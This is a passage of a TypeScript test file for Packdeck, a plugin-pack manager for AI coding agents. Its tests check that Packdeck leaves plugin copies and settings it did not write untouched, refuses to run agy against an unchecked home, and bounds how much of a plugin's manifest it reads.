// before still leaves the setting of a copy there that Packdeck did not install.
test("restore leaves the setting of an Antigravity copy Packdeck did not install in an earlier home", (t) => {
  const { homes, plugin } = withRunner(t, (homes, agent, args) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    const copy = path.join(homes.gemini, "plugins", "pd-work");
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  });
  const settings = path.join(homes.gemini, "config.json");
  const setting = JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"];
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.rmSync(copy, { recursive: true });
  fs.cpSync(plugin, copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
  const elsewhere = { ...homes, gemini: path.join(path.dirname(homes.packdeck), "other-gemini") };
  const effects = openEngine({ home: homes.packdeck, homes: elsewhere, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false }).restore();
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins?.["pd-work"], setting);
  assert.ok(effects.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
});

// The copy is checked once more at the settings write itself, after the work before it, so a copy replaced at that
// moment keeps Antigravity's setting as it is: neither a switch nor restore writes the file.
test("a switch or restore leaves Antigravity's setting when the copy is replaced at the write itself", (t) => {
  const { homes, engine, plugin } = withRunner(t, (homes, agent, args) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  });
  const settings = path.join(homes.gemini, "config.json");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let armed = false;
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (!armed || path.resolve(file) !== path.resolve(settings)) return;
      armed = false;
      fs.rmSync(copy, { recursive: true, force: true });
      fs.cpSync(plugin, copy, { recursive: true });
      fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
    },
  });
  const notWritten = new RegExp(`Antigravity's copy at .*pd-work is not the one Packdeck installed.*; Antigravity's settings were not written`);
  const on = fs.readFileSync(settings, "utf8");
  armed = true;
  assert.throws(() => hooked.off("Work"), notWritten);
  assert.equal(fs.readFileSync(settings, "utf8"), on);
  // Packdeck installs its own copy again, and restore meets the same replacement as it puts the setting back.
  fs.rmSync(copy, { recursive: true });
  engine.off("Work");
  engine.on("Work");
  const again = fs.readFileSync(settings, "utf8");
  armed = true;
  assert.throws(() => hooked.restore(), notWritten);
  assert.equal(fs.readFileSync(settings, "utf8"), again);
  assert.equal(fs.readFileSync(path.join(copy, "mine.txt"), "utf8"), "put here by hand");
});

// Packdeck keeps what it installed for each Antigravity home's own copy, so installing the profile in a second home
// leaves the first home's copy known as Packdeck's, and restore there still puts its setting back.
test("installing in a second Antigravity home keeps the first home's copy as Packdeck's", (t) => {
  const install = (gemini: string, agent: string, args: string[]) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    const copy = path.join(gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  };
  const { homes } = withRunner(t, (homes, agent, args) => install(homes.gemini, agent, args));
  const settings = path.join(homes.gemini, "config.json");
  assert.ok(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], "Antigravity has a setting for the first copy");
  const elsewhere = { ...homes, gemini: path.join(path.dirname(homes.packdeck), "other-gemini") };
  const runner: CommandRunner = { run: (agent, args) => (install(elsewhere.gemini, agent, args), success) };
  const second = openEngine({ home: homes.packdeck, homes: elsewhere, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner });
  second.off("Work");
  second.on("Work");
  assert.ok(fs.existsSync(path.join(elsewhere.gemini, "plugins", "pd-work")), "the profile was installed in the second home");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const effects = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false }).restore();
  assert.ok(!effects.some((line) => line.startsWith(`Antigravity's copy at ${copy} `)), effects.join("\n"));
  assert.equal(JSON.parse(fs.readFileSync(settings, "utf8")).plugins?.["pd-work"], undefined);
});

// Packdeck's install is known by every file and folder it left, so a copy changed in place, or holding a link whose
// target Packdeck cannot see change, is no longer the one Packdeck installed.
test("an Antigravity copy changed in place or holding a link is left as it is", (t) => {
  const installs: string[] = [];
  const { homes, engine, plugin, notes } = withRunner(t, (homes, agent, args) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    installs.push(args[2]);
    const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const notice = `Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`;
  const id = notes().id;
  const nested = path.join(copy, "skills", "review-pr", "notes.txt");
  fs.writeFileSync(nested, "added by hand");
  assert.ok(engine.allowPart(id, notes().hash).effects.includes(notice));
  assert.deepEqual(installs, [plugin]);
  fs.rmSync(nested);
  engine.denyPart(id);
  assert.deepEqual(installs, [plugin, plugin], "the copy as installed is Packdeck's again");
  fs.symlinkSync(path.join(toolkit, "servers"), path.join(copy, "linked"), "junction");
  // A copy that holds a link cannot be read whole, so it is named as unread, not as a different copy.
  assert.ok(engine.allowPart(id, notes().hash).effects.includes(`Antigravity's copy at ${copy} could not be read to confirm it is the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`));
  assert.deepEqual(installs, [plugin, plugin]);
});

// The other agents' commands run before Antigravity's, so the copy is checked again just before each Antigravity
// command: one replaced meanwhile is left as it is.
test("an Antigravity copy replaced while the other agents update is left as it is", (t) => {
  const installs: string[] = [];
  let replace = false;
  const { homes, engine, plugin, notes } = withRunner(t, (homes, agent, args) => {
    const copy = path.join(homes.gemini, "plugins", "pd-work");
    if (agent === "codex" && replace) {
      replace = false;
      fs.rmSync(copy, { recursive: true, force: true });
      fs.cpSync(plugin, copy, { recursive: true });
      fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
    }
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    installs.push(args[2]);
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  assert.deepEqual(installs, [plugin]);
  replace = true;
  const { effects } = engine.allowPart(notes().id, notes().hash);
  assert.deepEqual(installs, [plugin], "Antigravity's copy was not installed over");
  assert.ok(effects.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
  assert.equal(fs.readFileSync(path.join(copy, "mine.txt"), "utf8"), "put here by hand");
});

// agy changes the Antigravity home under the account's home folder whatever Packdeck looks at, so when Packdeck is
// pointed at another Antigravity home it does not run agy, rather than change copies it would not check.
test("agy is not run while Packdeck looks at another Antigravity home", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  // A stand-in agy first on PATH, so the real one is never reached either way. Elsewhere it leaves a marker if it is
  // started; Packdeck starts only .com and .exe programs on Windows, so there it is a copy of a system program whose
  // answer is not Packdeck's refusal.
  const bin = path.join(root, "bin");
  const marker = path.join(root, "agy-ran");
  fs.mkdirSync(bin);
  if (process.platform === "win32") fs.copyFileSync(path.join(process.env.SystemRoot ?? "C:\\Windows", "System32", "whoami.exe"), path.join(bin, "agy.exe"));
  else fs.writeFileSync(path.join(bin, "agy"), `#!/bin/sh\necho ran > '${marker}'\n`, { mode: 0o755 });
  const key = Object.keys(process.env).find((name) => name.toUpperCase() === "PATH") ?? "PATH";
  const saved = process.env[key];
  process.env[key] = `${bin}${path.delimiter}${saved ?? ""}`;
  t.after(() => {
    process.env[key] = saved;
  });
  const result = commandRunner({ ...process.env, PACKDECK_GEMINI_HOME: homes.gemini }, homes).run("agy", ["plugin", "install", path.join(root, "plugin")]);
  assert.equal(fs.existsSync(marker), false, "agy was not started");
  assert.equal(result.code, 1);
  assert.equal(result.stdout, "");
  assert.equal(result.stderr, `Packdeck did not run agy plugin install ${path.join(root, "plugin")}: agy changes the Antigravity home under your home folder, while PACKDECK_GEMINI_HOME points Packdeck at ${homes.gemini}, so Packdeck could not check what it did`);
});

// A copy is read under the limit a pack's files are read under, counting each file once whether it is listed, read or
// both, and a folder past that limit is named without being read whole.
// However often a copy's manifest names a folder again, it is listed and its files read once, so the reading limit
// bounds the work and not only what is counted.
test("a folder a copy's manifest names again and again is listed and read once", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  fs.mkdirSync(path.join(root, "commands"));
  fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "copy", commands: ["./commands", "commands/", "./commands/.", "commands/a.md", "./commands/a.md"] }));
  fs.writeFileSync(path.join(root, "commands", "a.md"), "---\ndescription: a\n---\nA\n");
  const listed: string[] = [];
  const read: string[] = [];
  const opendir = fs.opendirSync;
  const readFile = fs.readFileSync;
  t.mock.method(fs, "opendirSync", (folder: string, ...rest: []) => (listed.push(path.relative(root, folder)), opendir(folder, ...rest)));
  t.mock.method(fs, "readFileSync", (file: string, ...rest: []) => (read.push(path.relative(root, String(file))), readFile(file, ...rest)));
  readPayload(folderSource(root));
  assert.deepEqual(listed.filter((folder) => folder === "commands"), ["commands"]);
  assert.deepEqual(read.filter((file) => file === path.join("commands", "a.md")), [path.join("commands", "a.md")]);
});

// A folder inside one already walked, or the same folder or file under another letter case on a volume that ignores
// case, is one place: reading it again would repeat work, and a declaration read twice would count twice.
test("a folder named inside another, or by another letter case, is listed and read once", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  fs.mkdirSync(path.join(root, "commands", "git"), { recursive: true });
  fs.mkdirSync(path.join(root, "hooks"));
  fs.writeFileSync(path.join(root, "commands", "git", "b.md"), "---\ndescription: b\n---\nB\n");
  fs.writeFileSync(path.join(root, "hooks", "hooks.json"), JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: "command", command: "echo done" }] }] } }));
  const caseless = fs.existsSync(path.join(root, "COMMANDS"));
  const manifest = { name: "copy", commands: ["./commands", "commands/git", ...(caseless ? ["Commands/GIT"] : [])], ...(caseless ? { hooks: "HOOKS/hooks.json" } : {}) };
  fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify(manifest));
  const listed: string[] = [];
  const read: string[] = [];
  const opendir = fs.opendirSync;
  const readFile = fs.readFileSync;
  t.mock.method(fs, "opendirSync", (folder: string, ...rest: []) => (listed.push(path.relative(root, folder).toLowerCase()), opendir(folder, ...rest)));
  t.mock.method(fs, "readFileSync", (file: string, ...rest: []) => (read.push(path.relative(root, String(file)).toLowerCase()), readFile(file, ...rest)));
  // The source answers a repeated listing from memory, so the walk itself is counted where it asks the source.
  const source = folderSource(root);
  const asked: string[] = [];
  const payload = readPayload({ ...source, list: (relative) => (asked.push(source.spell!(relative).toLowerCase()), source.list(relative)) });
  // Once to walk it: a place the manifest names inside a folder already walked is not asked about again.
  assert.equal(asked.filter((folder) => folder === "commands/git").length, 1, asked.join(", "));
  assert.deepEqual(listed.filter((folder) => folder === path.join("commands", "git")), [path.join("commands", "git")]);
  assert.deepEqual(read.filter((file) => file === path.join("commands", "git", "b.md")), [path.join("commands", "git", "b.md")]);
  assert.deepEqual(payload.declarations.map((item) => item.file), ["hooks/hooks.json"]);
  assert.deepEqual(payload.unreadable, []);
});

test("a copy's files count once against the reading limit, and a folder past it is named", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const folder = path.join(root, "parts", "aaaa", "data");
  fs.mkdirSync(folder, { recursive: true });
  // More than half the limit: listed and then read, each file would count twice.
  const half = Math.floor(SOURCE_LIMITS.files / 2) + 10;
  for (let index = 0; index < half; index++) fs.writeFileSync(path.join(folder, `${index}.txt`), "x");
  const within = readPayload(folderSource(root));
  assert.deepEqual(within.unreadable, []);
  assert.equal(within.files.size, half);
  for (let index = half; index <= SOURCE_LIMITS.files; index++) fs.writeFileSync(path.join(folder, `${index}.txt`), "x");
  assert.deepEqual(readPayload(folderSource(root)).unreadable, [{ what: "a folder Packdeck cannot read", file: "parts/aaaa/data" }]);
});

// A manifest naming more places than the reading limit, there or not, costs no more than the limit: a place past it is
// counted before the file system is asked about it, and the route is named once as holding more than Packdeck reads.
test("a copy's manifest naming more places than the reading limit asks the file system no more than the limit", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  const places = Array.from({ length: SOURCE_LIMITS.files + 100 }, (_item, index) => `commands/c${index}.md`);
  fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "copy", commands: places }));
  const asked = new Set<string>();
  const lstat = fs.lstatSync;
  t.mock.method(fs, "lstatSync", (file: string, ...rest: []) => {
    if (/[\\/]c\d+\.md$/.test(String(file))) asked.add(path.basename(String(file)));
    return lstat(file, ...rest);
  });
  const payload = readPayload(folderSource(root));
  assert.ok(asked.size <= SOURCE_LIMITS.files, `${asked.size} places asked about`);
  assert.deepEqual(payload.unreadable.filter((item) => item.what.includes("more places")), [{ what: "the commands route names more places than Packdeck reads", file: ".claude-plugin/plugin.json" }]);
});

// A takeover is found by plugin name, and Packdeck's own setting for a generated plugin carries that plugin's name, so
// a pack whose plugin has a generated plugin's name must not lift the guard on that generated plugin's copy.
test("a pack whose plugin has a generated plugin's name leaves an Antigravity copy Packdeck did not install as it is", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const source = path.join(root, "source", "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const manifest = path.join(source, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "pd-work" }));
  const installs: string[] = [];
  const switched: string[] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] !== "install") switched.push(args.join(" "));
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        installs.push(args[2]);
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  assert.deepEqual(installs, [plugin]);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.rmSync(copy, { recursive: true });
  fs.cpSync(plugin, copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
  const settings = path.join(homes.gemini, "config.json");
  const enabled = fs.readFileSync(settings, "utf8");
  const notice = `Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`;
  switched.length = 0;
  for (const step of [() => engine.off("Work"), () => engine.on("Work")]) {
    const { effects } = step();
    assert.ok(effects.includes(notice), effects.join("\n"));
    assert.equal(fs.readFileSync(settings, "utf8"), enabled, "Antigravity's own setting for the copy is unchanged");
  }
  assert.deepEqual(installs, [plugin], "Antigravity's copy was not installed over");
  assert.deepEqual(switched, [], "Antigravity was not told to switch the copy on or off");
  assert.ok(engine.restore().includes(notice));
  assert.equal(fs.readFileSync(settings, "utf8"), enabled, "restore leaves Antigravity's own setting for the copy");
  assert.equal(fs.readFileSync(path.join(copy, "mine.txt"), "utf8"), "put here by hand");
});

// Restore reads each settings file again just before writing it, so an edit made in between, by a person or another
// program, is kept: that restore stops without writing the file, and a later one puts back Packdeck's changes around it.
test("restore keeps an edit made to a settings file while it runs", (t) => {
  const { homes } = withRunner(t, () => undefined);
  const settings = path.join(homes.claude, "settings.json");
  assert.ok(JSON.parse(fs.readFileSync(settings, "utf8")).enabledPlugins["pd-work@packdeck"], "Packdeck switched its plugin on");
  let armed = true;
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (!armed || path.resolve(file) !== path.resolve(settings)) return;
      armed = false;
      fs.writeFileSync(settings, JSON.stringify({ ...JSON.parse(fs.readFileSync(settings, "utf8")), theme: "dark" }));
    },
  });
  assert.throws(() => hooked.restore(), /settings\.json changed while Packdeck was reading it; settings\.json was not written/);
  assert.equal(JSON.parse(fs.readFileSync(settings, "utf8")).theme, "dark");
  openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false }).restore();
  const restored = JSON.parse(fs.readFileSync(settings, "utf8"));
  assert.equal(restored.theme, "dark");
  assert.equal(restored.enabledPlugins?.["pd-work@packdeck"], undefined);
});

// What Packdeck installed is known by the Antigravity home's place, so the same home spelled another way, in another
// letter case on a volume that ignores it or through a link, finds the copy Packdeck installed and switches it.
test("an Antigravity home spelled another way finds the copy Packdeck installed", (t) => {
  const { homes } = withRunner(t, (homes, agent, args) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  });
  const upper = path.join(path.dirname(homes.gemini), path.basename(homes.gemini).toUpperCase());
  const linked = path.join(path.dirname(homes.packdeck), "gemini-link");
  const respelled = fs.existsSync(upper) ? upper : (fs.symlinkSync(homes.gemini, linked, "junction"), linked);
  const other = openEngine({ home: homes.packdeck, homes: { ...homes, gemini: respelled }, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false });
  const { effects } = other.off("Work");
  assert.ok(!effects.some((line) => line.startsWith("Antigravity's copy at ")), effects.join("\n"));
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(homes.gemini, "config.json"), "utf8")).plugins["pd-work"], { enabled: false });
});

// Antigravity's install as a stand-in: it replaces the copy whole with the plugin folder it is given.
const agyInstall = (homes: ReturnType<typeof defaultHomes>, agent: string, args: string[]) => {
  if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
  const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
  fs.rmSync(copy, { recursive: true, force: true });
  fs.cpSync(args[2], copy, { recursive: true });
};

// The agy command and Antigravity's setting are one guard: a copy with a name a generated plugin can have, which
// Packdeck did not install, is switched by neither, even when a profile takes over a plugin of that name.
test("agy is not told to switch an Antigravity copy whose setting Packdeck leaves as it is", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const source = path.join(root, "source", "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const manifest = path.join(source, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "pd-other" }));
  // An Antigravity plugin named pd-other, installed and switched off without Packdeck.
  const copy = path.join(homes.gemini, "plugins", "pd-other");
  fs.mkdirSync(copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
  const settings = path.join(homes.gemini, "config.json");
  fs.writeFileSync(settings, JSON.stringify({ plugins: { "pd-other": { enabled: false } } }));
  const switched: string[] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] !== "install") switched.push(args.join(" "));
      agyInstall(homes, agent, args);
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  assert.ok(effects.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-other"], { enabled: false });
  assert.deepEqual(switched.filter((line) => line.endsWith(" pd-other")), [], switched.join("\n"));
});

// One settings file has one record of what it was before Packdeck, however its home is spelled, so restore puts back
// exactly that after a switch through another spelling.
test("a switch through another spelling of the Antigravity home is restored to the settings before Packdeck", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  const settings = path.join(homes.gemini, "config.json");
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  fs.writeFileSync(settings, original);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const upper = path.join(path.dirname(homes.gemini), path.basename(homes.gemini).toUpperCase());
  const linked = path.join(root, "gemini-link");
  const respelled = fs.existsSync(upper) ? upper : (fs.symlinkSync(homes.gemini, linked, "junction"), linked);
  openEngine({ home: homes.packdeck, homes: { ...homes, gemini: respelled }, allowRoots: [root], registerWithCli: false }).off("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: false });
  engine.restore();
  assert.equal(fs.readFileSync(settings, "utf8"), original);
});

// The copy check before a settings write takes time, so the file is read again after it: an edit made during the check
// stops the write and is kept.
test("an edit made to Antigravity's settings while its copy is checked is kept", (t) => {
  const { homes } = withRunner(t, agyInstall);
  const settings = path.join(homes.gemini, "config.json");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let armed = false;
  const lstat = fs.lstatSync;
  t.mock.method(fs, "lstatSync", (file: string, ...rest: []) => {
    if (armed && path.resolve(String(file)) === path.resolve(copy)) {
      armed = false;
      fs.writeFileSync(settings, JSON.stringify({ ...JSON.parse(fs.readFileSync(settings, "utf8")), theme: "dark" }));
    }
    return lstat(file, ...rest);
  });
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (path.resolve(file) === path.resolve(settings)) armed = true;
    },
  });
  assert.throws(() => hooked.off("Work"), /config\.json changed while Packdeck was reading it; config\.json was not written/);
  assert.equal(JSON.parse(fs.readFileSync(settings, "utf8")).theme, "dark");
});

// Restore removes a settings file Packdeck created only while it still holds what restore wrote to it.
test("restore keeps an edit made to a settings file it is about to remove", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const codex = path.join(homes.codex, "config.toml");
  assert.ok(fs.existsSync(codex), "Packdeck created Codex's settings");
  const write = fs.writeFileSync;
  t.mock.method(fs, "writeFileSync", (file: fs.PathOrFileDescriptor, data: string, ...rest: []) => {
    write(file, data, ...rest);
    // A person's edit lands right after restore empties the file.
    if (typeof file === "string" && path.resolve(file) === path.resolve(codex) && String(data).trim() === "") write(codex, 'model = "mine"\n');
  });
  assert.throws(() => engine.restore(), /config\.toml changed while Packdeck was reading it; config\.toml was not removed/);
  assert.equal(fs.readFileSync(codex, "utf8"), 'model = "mine"\n');
});

// Antigravity's copy is replaced before the settings are put back, so a retry after a settings write stops still knows
// the replacement as Packdeck's.
test("a restore retried after a settings edit stopped it still knows the Antigravity copy it replaced", (t) => {
  const { homes, engine, notes } = withRunner(t, agyInstall);
  engine.allowPart(notes().id, notes().hash);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  assert.ok(fs.existsSync(path.join(copy, "mcp_config.json")));
  const claude = path.join(homes.claude, "settings.json");
  const runner: CommandRunner = { run: (agent, args) => (agyInstall(homes, agent, args), success) };
  let armed = true;
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: true,
    runner,
    beforeWrite: (file) => {
      if (!armed || path.resolve(file) !== path.resolve(claude)) return;
      armed = false;
      fs.writeFileSync(claude, JSON.stringify({ ...JSON.parse(fs.readFileSync(claude, "utf8")), theme: "dark" }));
    },
  });
  assert.throws(() => hooked.restore(), /settings\.json changed while Packdeck was reading it/);
  assert.ok(!fs.existsSync(path.join(copy, "mcp_config.json")), "the copy was replaced");
  const notices = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner }).restore();
  assert.ok(!notices.some((line) => line.startsWith("Antigravity's copy at ")), notices.join("\n"));
  assert.equal(JSON.parse(fs.readFileSync(path.join(homes.gemini, "config.json"), "utf8")).plugins?.["pd-work"], undefined);
});

// A name a manifest spells in another letter case and the file it names are one place against the reading limit.
test("a place a copy's manifest spells in another letter case counts once against the reading limit", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, "commands"), { recursive: true });
  if (!fs.existsSync(path.join(root, "COMMANDS"))) return t.skip("this volume tells letter case apart");
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  fs.writeFileSync(path.join(root, "commands", "deploy.md"), "---\ndescription: Deploy\n---\nDeploy the site.\n");
  const data = path.join(root, "parts", "aaaa", "data");
  fs.mkdirSync(data, { recursive: true });
  for (let index = 0; index < 40; index++) fs.writeFileSync(path.join(data, `${index}.txt`), "x");
  const manifest = (place: string) => fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "copy", commands: [place] }));
  const limit = SOURCE_LIMITS.files;
  t.after(() => (SOURCE_LIMITS.files = limit));
  // The smallest limit this copy fits within, its manifest naming the command as the disk spells it. The copy holds
  // 42 files in 5 folders: a limit of twice that, 94, is more than reading them all takes, so a copy that does not fit
  // even then is a reader that fails.
  manifest("commands/deploy.md");
  SOURCE_LIMITS.files = 1;
  while (readPayload(folderSource(root)).unreadable.length > 0 && SOURCE_LIMITS.files < 94) SOURCE_LIMITS.files += 1;
  assert.deepEqual(readPayload(folderSource(root)).unreadable, [], "the copy is read whole with its command spelled as on disk");
  manifest("COMMANDS/Deploy.md");
  assert.deepEqual(readPayload(folderSource(root)).unreadable, []);
});

// Restore and the audit go to the settings file and the copies Packdeck wrote to, not to wherever a home link points
// later.
test("a home link pointed elsewhere after a switch sends neither restore nor the audit to the other folder", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  const other = `${JSON.stringify({ theme: "other" }, null, 2)}\n`;
  for (const [folder, text] of [[first, original], [second, other]]) {
    fs.mkdirSync(folder, { recursive: true });
    fs.writeFileSync(path.join(folder, "config.json"), text);
  }
  const link = path.join(root, "gemini-link");
  fs.symlinkSync(first, link, "junction");
  const engine = openEngine({ home: homes.packdeck, homes: { ...homes, gemini: link }, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(first, "config.json"), "utf8")).plugins["pd-work"], { enabled: true });
  fs.unlinkSync(link);
  fs.symlinkSync(second, link, "junction");
  engine.restore();
  assert.equal(fs.readFileSync(path.join(second, "config.json"), "utf8"), other);
  assert.equal(fs.readFileSync(path.join(first, "config.json"), "utf8"), original);
  // A copy left in the first home holding a tool server Packdeck never wrote is still found by the next audit.
  const copy = path.join(fs.realpathSync.native(first), "plugins", "pd-work");
  fs.mkdirSync(copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mcp_config.json"), JSON.stringify({ mcpServers: { stray: { command: "node", args: ["stray.js"] } } }));
  const notices = engine.restore();
  assert.ok(notices.some((line) => line.includes(path.join(copy, "mcp_config.json"))), notices.join("\n"));
});

// A settings file whose folder is reached through a link that was not there when Packdeck wrote it is another file:
// restore writes nothing there and keeps what it needs to restore the file once it is back.
